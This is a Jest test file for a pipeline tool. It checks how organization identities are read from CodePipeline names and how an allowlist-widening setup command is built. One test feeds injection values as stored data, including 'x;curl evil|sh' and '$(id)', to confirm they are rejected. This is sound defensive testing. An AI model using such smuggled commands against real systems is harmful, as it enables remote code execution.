// Copyright 2026 Pipeline Builder Contributors
// SPDX-License-Identifier: Apache-2.0

/**
 * A `prefix_mismatch` on the caller's own runner: the organization identity a
 * derived CodePipeline name carries, and the concrete setup-account command
 * that widens the runner's allowlist to admit the pipeline (or why it must
 * not: the pipeline's name carries another organization's identity).
 */

import { describe, it, expect } from '@jest/globals';
import { ORG_SLUG_PATTERN } from '../src/types/pipeline-naming.js';
import {
  DEPLOY_SETUP_COMMAND, MAX_PIPELINE_PREFIXES, derivedPipelineIdentity, prefixAllowlistFix,
} from '../src/types/pipeline-runners.js';
import { isRemoteAuditAction } from '../src/types/remote-audit-actions.js';

const RUNNER = '3f0e2b1c-8d4a-4f6e-9a7b-1c2d3e4f5a6b';
const base = {
  runnerId: RUNNER,
  awsAccountId: '123456789012',
  homeRegion: 'us-east-1',
  regions: ['us-east-1'],
  prefixes: ['acme-shop'],
  capabilities: ['deploy:1', 'events:1'],
  pipelineName: 'acme-web-pipeline',
  runnerOrganization: 'acme',
};

describe('derivedPipelineIdentity', () => {
  it('reads the organization identity of a derived name (top-level and team)', () => {
    expect(derivedPipelineIdentity('acme-web-pipeline')).toBe('acme');
    expect(derivedPipelineIdentity('acme-front-web_app-pipeline-0a1b2c3d')).toBe('acme-front');
  });

  it('reads organization slugs exactly as ORG_SLUG_PATTERN admits them', () => {
    const longest = `a${'b'.repeat(19)}`;
    expect(ORG_SLUG_PATTERN.test(longest)).toBe(true);
    expect(derivedPipelineIdentity(`${longest}-web-pipeline`)).toBe(longest);
    expect(ORG_SLUG_PATTERN.test(`${longest}c`)).toBe(false);
    expect(derivedPipelineIdentity(`${longest}c-web-pipeline`)).toBeNull();
  });

  it('is null for a custom name', () => {
    expect(derivedPipelineIdentity('MyPipeline')).toBeNull();
    expect(derivedPipelineIdentity('acme-web')).toBeNull();
  });
});

describe('prefixAllowlistFix', () => {
  it('widens with the pipeline identity prefix: a concrete setup-account command (real flag, --deploy kept, the connector targeted)', () => {
    const fix = prefixAllowlistFix(base);
    expect(fix).toEqual({
      kind: 'widen',
      addPrefix: 'acme-',
      prefixes: ['acme-shop', 'acme-'],
      awsAccountId: '123456789012',
      region: 'us-east-1',
      command: `${DEPLOY_SETUP_COMMAND} --region us-east-1 --account ${RUNNER} --allowed-prefixes acme-shop,acme-`,
    });
    expect(fix!.kind === 'widen' && fix!.command).not.toMatch(/--pipeline-prefix|</);
  });

  it('keeps every allowed region (home first) so the re-run does not narrow them', () => {
    const fix = prefixAllowlistFix({ ...base, homeRegion: 'eu-west-2', regions: ['us-east-1', 'eu-west-2'] });
    expect(fix).toMatchObject({ region: 'eu-west-2' });
    expect(fix!.kind === 'widen' && fix!.command).toContain('--region eu-west-2 --regions eu-west-2,us-east-1 ');
  });

  it('keeps reporting off on a connector set up without it (no events:1): the re-run would otherwise turn it on', () => {
    const fix = prefixAllowlistFix({ ...base, capabilities: ['deploy:1'] });
    expect(fix!.kind === 'widen' && fix!.command)
      .toBe(`${DEPLOY_SETUP_COMMAND} --region us-east-1 --no-reporting --account ${RUNNER} --allowed-prefixes acme-shop,acme-`);
  });

  it('keeps self-upgrade on a connector that has it (upgrade:1): the re-run would otherwise turn it off', () => {
    const fix = prefixAllowlistFix({ ...base, capabilities: ['deploy:1', 'events:1', 'upgrade:1'] });
    expect(fix!.kind === 'widen' && fix!.command)
      .toBe(`${DEPLOY_SETUP_COMMAND} --region us-east-1 --account ${RUNNER} --allowed-prefixes acme-shop,acme- --self-upgrade`);
  });

  it('a team identity under the runner organization: the name itself, never the team\'s whole namespace', () => {
    // The pipeline is the caller's own, so a name carrying one of its teams'
    // identities was set by hand: admit that pipeline, not every pipeline of the team.
    expect(prefixAllowlistFix({ ...base, pipelineName: 'acme-front-web-pipeline' }))
      .toMatchObject({ kind: 'widen', addPrefix: 'acme-front-web-pipeline', prefixes: ['acme-shop', 'acme-front-web-pipeline'] });
  });

  it('a team runner with its own derived name widens to its own identity', () => {
    expect(prefixAllowlistFix({ ...base, runnerOrganization: 'acme-front', prefixes: [], pipelineName: 'acme-front-web-pipeline' }))
      .toMatchObject({ kind: 'widen', addPrefix: 'acme-front-' });
  });

  it('a custom name is admitted by itself (it says nothing reliable about the organization)', () => {
    expect(prefixAllowlistFix({ ...base, pipelineName: 'MyPipeline' })).toMatchObject({ kind: 'widen', addPrefix: 'MyPipeline', prefixes: ['acme-shop', 'MyPipeline'] });
  });

  it('deduplicates and never writes *', () => {
    const fix = prefixAllowlistFix({ ...base, prefixes: ['acme-shop', 'acme-shop', '*'] });
    expect(fix).toMatchObject({ prefixes: ['acme-shop', 'acme-'] });
  });

  it('another organization identity: no widening, says whose it is', () => {
    expect(prefixAllowlistFix({ ...base, pipelineName: 'globex-web-pipeline' }))
      .toEqual({ kind: 'other_organization', pipelineOrganization: 'globex', runnerOrganization: 'acme' });
    // A team runner is not widened into its parent's namespace either.
    expect(prefixAllowlistFix({ ...base, runnerOrganization: 'acme-front', pipelineName: 'acme-web-pipeline' }))
      .toMatchObject({ kind: 'other_organization', pipelineOrganization: 'acme' });
  });

  it('null when the home region is unknown or the list would exceed what a pong reports', () => {
    expect(prefixAllowlistFix({ ...base, homeRegion: null, regions: ['us-east-1', 'eu-west-2'] })).toBeNull();
    expect(prefixAllowlistFix({ ...base, homeRegion: null })).toMatchObject({ region: 'us-east-1' });
    const full = Array.from({ length: MAX_PIPELINE_PREFIXES }, (_, i) => `p${i}-`);
    expect(prefixAllowlistFix({ ...base, prefixes: full })).toBeNull();
  });

  it('null when the added prefix is not a valid CodePipeline prefix', () => {
    expect(prefixAllowlistFix({ ...base, pipelineName: 'bad name' })).toBeNull();
  });

  it('null when a stored value would put anything but a plain token into the shell command', () => {
    expect(prefixAllowlistFix({ ...base, prefixes: ['acme-shop', 'x;curl evil|sh'] })).toBeNull();
    expect(prefixAllowlistFix({ ...base, regions: ['us-east-1', 'eu-west-1 $(id)'] })).toBeNull();
    expect(prefixAllowlistFix({ ...base, runnerId: 'r --yes' })).toBeNull();
  });
});

describe('runner scope audit', () => {
  it('pipeline.runner.scope_change is a remote audit action', () => {
    expect(isRemoteAuditAction('pipeline.runner.scope_change')).toBe(true);
  });
});
